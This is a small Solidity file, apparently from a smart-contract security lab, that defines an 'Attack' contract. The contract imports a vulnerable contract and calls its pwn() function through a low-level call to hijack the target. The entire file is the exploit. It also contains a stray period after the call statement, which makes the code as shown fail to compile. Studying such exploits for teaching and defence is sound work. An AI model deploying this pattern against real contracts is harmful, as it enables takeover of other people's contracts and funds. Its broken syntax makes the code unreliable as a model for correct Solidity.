// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable1.sol";

contract Attack {
    address public hackMe;

    constructor(address _hackMe) {
        hackMe = _hackMe;
    }

    function attack() public {
        (bool success,) = hackMe.call(abi.encodeWithSignature("pwn()"));.
        require(success, "Call failed");
    }
}
